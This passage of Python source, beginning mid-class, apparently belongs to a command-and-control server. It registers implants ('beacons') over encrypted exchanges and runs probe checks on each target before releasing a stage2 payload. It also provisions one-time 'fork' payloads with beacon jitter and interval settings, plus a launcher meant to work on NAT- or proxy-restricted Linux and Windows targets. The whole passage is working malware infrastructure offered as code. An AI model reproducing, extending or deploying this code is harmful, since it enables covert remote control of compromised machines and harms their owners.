        stage2 = record.get("_source") or ""
        if not stage2:
            return {"phase": "rejected", "checks": [{"name": "stage2 generation", "passed": False, "detail": "source unavailable"}]}
        return {
            "phase": "online",
            "beacon_id": payload["beacon_id"],
            "token": payload["token"],
            "stage2": stage2,
        }

    def register(self, query: dict, client_ip: str = "") -> dict:
        deployment_id = str(query.get("deployment_id", ""))
        one_time_id = str(query.get("one_time_id", ""))
        client_pub = str(query.get("client_pub", ""))
        encoded = str(query.get("data", ""))
        deployment = self._deployment_by_one_time_id(one_time_id) if one_time_id else self._deployment_by_id(deployment_id)
        if not deployment or deployment.get("revoked"):
            return {"data": ""}
        expires_at = float(deployment.get("expires_at") or 0)
        if expires_at and expires_at <= time.time():
            return {"data": ""}
        deployment_id = str(deployment.get("deployment_id", ""))
        try:
            key = self._key(deployment, client_pub)
        except OnboardingError:
            return {"data": ""}
        try:
            inner = self._decrypt(key, encoded)
        except Exception:
            return {"data": ""}
        if one_time_id:
            if str(inner.get("one_time_id", "")) != one_time_id:
                return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "one-time identity", "passed": False}]})
        elif str(inner.get("deployment_id", "")) != deployment_id:
            return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "deployment", "passed": False}]})
        try:
            sent_at = float(inner.get("sent_at", 0) or 0)
        except (TypeError, ValueError):
            sent_at = 0
        nonce = str(inner.get("nonce", ""))
        if not nonce or len(nonce) < 16 or abs(time.time() - sent_at) > 300:
            return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "nonce/timestamp", "passed": False}]})
        if deployment.get("mode") == "registration":
            inner_token = str(inner.get("deployment_token", ""))
            expected = str(deployment.get("deployment_token_hash", ""))
            if not expected or not hmac.compare_digest(expected, hashlib.sha256(inner_token.encode()).hexdigest()):
                return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "deployment token", "passed": False}]})
        else:
            one_time_token = str(inner.get("one_time_token", ""))
            expected_one = str(deployment.get("one_time_token_hash", ""))
            if not expected_one or not hmac.compare_digest(expected_one, hashlib.sha256(one_time_token.encode()).hexdigest()):
                return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "one-time token", "passed": False}]})
        rules = self._rules()
        probe_rules = [rule for rule in rules if rule.get("plugin") != "onboard_ip" and rule.get("enabled", True)]
        probe = self._probe_code_for_rules(probe_rules)
        registration_id = new_id("reg_")
        registration = {
            "registration_id": registration_id,
            "deployment_id": deployment_id,
            "beacon_id": "",
            "instance_token": "",
            "client_pub": client_pub,
            "client_ip": client_ip,
            "mode": deployment.get("mode", "registration"),
            "created_at": now_iso(),
            "status": "pending_verify",
            "probes": probe["probes"],
            "online_attempted": False,
            "python_template_id": str(deployment.get("python_template_id") or ""),
            "python_template_name": str(deployment.get("python_template_name") or ""),
            "python_profile": str(deployment.get("python_profile") or "py3_modern"),
            "callback_target": str(deployment.get("callback_target") or ""),
        }
        def reserve_registration(stored):
            dep = stored.setdefault("deployments", {}).get(deployment_id)
            if not dep or dep.get("revoked"):
                return False
            nonces = dict(dep.get("onboarding_nonces") or {})
            now_ts = time.time()
            nonces = {key: value for key, value in nonces.items() if isinstance(value, (int, float)) and now_ts - value <= 600}
            if nonce in nonces:
                return False
            max_instances = max(1, min(MAX_REGISTRATION_INSTANCES, int(dep.get("max_instances", 1))))
            if dep.get("mode") in {"one_time", "fork"}:
                if dep.get("one_time_consumed_at"):
                    return False
            active = [
                item for item in (stored.get("registrations") or {}).values()
                if item.get("deployment_id") == deployment_id and item.get("status") in {"pending_verify", "verified", "online"}
            ]
            if len(active) >= max_instances:
                return False
            nonces[nonce] = now_ts
            dep["onboarding_nonces"] = nonces
            if dep.get("mode") in {"one_time", "fork"}:
                dep["one_time_consumed_at"] = now_iso()
                dep["one_time_consumed_nonce"] = nonce
            stored.setdefault("registrations", {})[registration_id] = registration
            return True
        if not self.store.update(reserve_registration):
            return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "instance limit", "passed": False}]})
        return self._seal_response(key, {
            "phase": "verify",
            "registration_id": registration_id,
            "code": probe["code"],
            "checks": [],
        })

    def verify(self, body: dict, client_ip: str = "") -> dict:
        registration_id = str(body.get("registration_id", ""))
        client_pub = str(body.get("client_pub", ""))
        data = self.store.load()
        registration = (data.get("registrations") or {}).get(registration_id)
        if not registration or registration.get("status") != "pending_verify":
            return {"data": ""}
        if not hmac.compare_digest(str(client_pub), str(registration.get("client_pub", ""))):
            return {"data": ""}
        deployment = self._deployment_by_id(str(registration.get("deployment_id", "")))
        if not deployment or deployment.get("revoked") or (float(deployment.get("expires_at") or 0) and float(deployment["expires_at"]) <= time.time()):
            return {"data": ""}
        try:
            key = self._key(deployment, client_pub)
        except OnboardingError:
            return {"data": ""}
        try:
            inner = self._decrypt(key, str(body.get("data", "")))
        except Exception:
            return {"data": ""}
        probe_results = inner.get("probe_results") or {}
        values = {}
        bad = []
        for temp_id, plugin_name in (registration.get("probes") or {}).items():
            item = probe_results.get(temp_id)
            if not isinstance(item, dict) or not item.get("ok"):
                bad.append({"id": temp_id, "name": plugin_name, "plugin": plugin_name, "passed": False, "detail": (item or {}).get("error", "probe result missing")})
                continue
            values[plugin_name] = item.get("value")
        if bad:
            self.store.update(lambda stored: stored.setdefault("registrations", {}).get(registration_id, {}).update({"status": "verify_rejected"}))
            return self._seal_response(key, {"phase": "rejected", "registration_id": registration_id, "checks": bad})
        result = self._evaluate_rules(self._rules(), values, client_ip)
        if not result.get("ok"):
            self.store.update(lambda stored: stored.setdefault("registrations", {}).get(registration_id, {}).update({"status": "verify_rejected"}))
            return self._seal_response(key, {"phase": "rejected", "registration_id": registration_id, "checks": result.get("checks", [])})
        beacon_id = new_id("beacon_")
        instance_token = secrets.token_urlsafe(24)
        def mark_verified(stored):
            item = (stored.get("registrations") or {}).get(registration_id)
            if not item or item.get("status") != "pending_verify":
                return False
            if not hmac.compare_digest(str(item.get("client_pub", "")), str(client_pub)):
                return False
            dep = (stored.get("deployments") or {}).get(str(item.get("deployment_id", "")))
            if not dep or dep.get("revoked") or (float(dep.get("expires_at") or 0) and float(dep["expires_at"]) <= time.time()):
                return False
            item.update({
                "status": "verified",
                "beacon_id": beacon_id,
                "instance_token": instance_token,
                "verified_at": now_iso(),
                "online_attempted": False,
            })
            return True
        if not self.store.update(mark_verified):
            return {"data": ""}
        return self._seal_response(key, {
            "phase": "registered",
            "registration_id": registration_id,
            "beacon_id": beacon_id,
            "instance_token": instance_token,
            "checks": result.get("checks", []),
        })

    def online(self, body: dict, client_ip: str = "") -> dict:
        registration_id = str(body.get("registration_id", ""))
        client_pub = str(body.get("client_pub", ""))
        data = self.store.load()
        registration = (data.get("registrations") or {}).get(registration_id)
        if not registration or registration.get("status") != "verified" or registration.get("online_attempted"):
            return {"data": ""}
        if not hmac.compare_digest(str(client_pub), str(registration.get("client_pub", ""))):
            return {"data": ""}
        deployment = self._deployment_by_id(str(registration.get("deployment_id", "")))
        if not deployment or deployment.get("revoked") or (float(deployment.get("expires_at") or 0) and float(deployment["expires_at"]) <= time.time()):
            return {"data": ""}
        try:
            key = self._key(deployment, client_pub)
        except OnboardingError:
            return {"data": ""}
        try:
            inner = self._decrypt(key, str(body.get("data", "")))
        except Exception:
            return {"data": ""}
        if str(inner.get("beacon_id", "")) != str(registration.get("beacon_id", "")) or str(inner.get("instance_token", "")) != str(registration.get("instance_token", "")):
            return self._seal_response(key, {"phase": "rejected", "registration_id": registration_id, "checks": [{"name": "identity", "passed": False}]})
        def reserve_online(stored):
            item = (stored.get("registrations") or {}).get(registration_id)
            if not item or item.get("status") != "verified" or item.get("online_attempted"):
                return None
            if not hmac.compare_digest(str(item.get("client_pub", "")), str(client_pub)):
                return None
            dep = (stored.get("deployments") or {}).get(str(item.get("deployment_id", "")))
            if not dep or dep.get("revoked") or (float(dep.get("expires_at") or 0) and float(dep["expires_at"]) <= time.time()):
                return None
            used = int(dep.get("used_instances", 0) or 0)
            max_instances = max(1, min(MAX_REGISTRATION_INSTANCES, int(dep.get("max_instances", 1) or 1)))
            if used >= max_instances:
                return None
            dep["used_instances"] = used + 1
            item["online_attempted"] = True
            item["online_attempted_at"] = now_iso()
            item["status"] = "online_pending"
            return dict(item)
        reserved = self.store.update(reserve_online)
        if not reserved:
            return {"data": ""}
        result = self._issue_stage2(reserved, deployment, client_ip)
        if result.get("phase") == "online":
            self._complete_registration(registration_id, result)
        else:
            def rollback_online(stored):
                item = (stored.get("registrations") or {}).get(registration_id)
                if item and item.get("status") == "online_pending":
                    item["status"] = "verified"
                    item["online_attempted"] = False
                dep = (stored.get("deployments") or {}).get(str(reserved.get("deployment_id", "")))
                if dep:
                    dep["used_instances"] = max(0, int(dep.get("used_instances", 0) or 0) - 1)
            self.store.update(rollback_online)
        return self._seal_response(key, result)

    def _complete_registration(self, registration_id: str, result: dict) -> None:
        def update(data):
            registration = data.get("registrations", {}).get(registration_id)
            if not registration:
                return
            registration.update({
                "status": "online",
                "online_at": now_iso(),
                "beacon_id": result.get("beacon_id", ""),
                "instance_token": result.get("token", ""),
            })
            deployment = data.get("deployments", {}).get(registration.get("deployment_id"))
            if deployment and deployment.get("mode") in {"one_time", "fork"}:
                deployment["revoked"] = True
                deployment["used_at"] = now_iso()
        self.store.update(update)
        if self._registered_tokens is not None:
            self._registered_tokens.add(str(result.get("token") or ""))

    def cleanup_stale(self, max_age_seconds: int = 86400) -> int:
        cutoff = time.time() - max(60, int(max_age_seconds))
        removed = 0
        def cleanup(data):
            nonlocal removed
            keep = {}
            for registration_id, item in (data.get("registrations") or {}).items():
                if item.get("status") not in {"pending_verify", "verify_rejected"}:
                    keep[registration_id] = item
                    continue
                try:
                    created = datetime.fromisoformat(str(item.get("created_at", ""))).timestamp()
                except Exception:
                    created = time.time()
                if created < cutoff:
                    removed += 1
                else:
                    keep[registration_id] = item
            data["registrations"] = keep
        self.store.update(cleanup)
        self._registered_tokens = None
        return removed

    def provision_fork(self, parent_payload: dict) -> dict:
        """Create a one-time bootstrap that re-runs the full registration flow."""
        stage2_listener_id = str(parent_payload.get("listener_id") or "")
        if not stage2_listener_id:
            # Compatibility for older active stage2 payload records that did
            # not persist listener_id: match the currently listening transport
            # with the same protocol and port.
            parent_protocol = str(parent_payload.get("protocol") or "").lower()
            try:
                parent_port = int(parent_payload.get("port") or 0)
            except (TypeError, ValueError):
                parent_port = 0
            for candidate in self.runtime.listeners.list():
                if str(candidate.get("protocol") or "").lower() != parent_protocol:
                    continue
                try:
                    candidate_port = int(candidate.get("port") or 0)
                except (TypeError, ValueError):
                    candidate_port = 0
                if candidate_port == parent_port and candidate.get("status") in {"listening", "starting"}:
                    stage2_listener_id = str(candidate.get("id") or "")
                    break
        if not stage2_listener_id:
            raise OnboardingError("fork parent has no stage2 listener")
        settings = parent_payload.get("settings") or {}
        parent_base = str(parent_payload.get("public_base") or "").strip().rstrip("/")
        if not parent_base:
            parent_download = str(parent_payload.get("download_url") or "")
            if "/p/" in parent_download:
                parent_base = parent_download.split("/p/", 1)[0].rstrip("/")
        result = self._create_download(
            kind="fork",
            stage2_listener_id=stage2_listener_id,
            name="Fork 注册载荷",
            max_instances=1,
            settings={
                "fast_interval": float(settings.get("fast_interval", 5)),
                "slow_interval": float(settings.get("slow_interval", 30)),
                "finish_delay": float(settings.get("finish_delay", 5)),
                "jitter": float(settings.get("jitter", 0.2)),
                "max_concurrent_tasks": int(settings.get("max_concurrent_tasks", 8)),
                "fallback_after_seconds": float(settings.get("fallback_after_seconds", 300)),
            },
            public_host=str(parent_payload.get("host") or ""),
            public_port=parent_payload.get("port") or None,
            template_id=str(parent_payload.get("python_template_id") or ""),
            protocol_override=str(parent_payload.get("protocol") or ""),
            public_base=parent_base,
            require_data_plane=False,
        )
        result["fork_parent_beacon_id"] = parent_payload.get("beacon_id", "")
        # Return the compressed launcher in the encrypted control response so
        # the child does not need to fetch it from the data plane.  This keeps
        # fork working on remote/NAT/proxy-restricted targets and on both
        # Linux and Windows.
        download_url = str(result.get("download_url") or "")
        download_token = download_url.rstrip("/").rsplit("/", 1)[-1] if download_url else ""
        transient = self.runtime.active_payloads.get(download_token) or {}
        launcher = str(transient.get("_normal_launcher") or "")
        if launcher:
            result["bootstrap_launcher"] = launcher
        return result


    def _registered_token_set(self) -> set[str]:
        if self._registered_tokens is None:
            data = self.store.load()
            self._registered_tokens = {
                str(item.get("instance_token"))
                for item in (data.get("registrations") or {}).values()
                if item.get("status") == "online" and item.get("instance_token")
            }
        return self._registered_tokens

    def is_registered_token(self, token: str) -> bool:
        token = str(token)
        if token in self._registered_token_set():
            return True
        # Do not cache misses: registrations can be completed by another path.
        data = self.store.load()
        for item in (data.get("registrations") or {}).values():
            if item.get("instance_token") == token and item.get("status") == "online":
                self._registered_tokens.add(token)
                return True
        return False
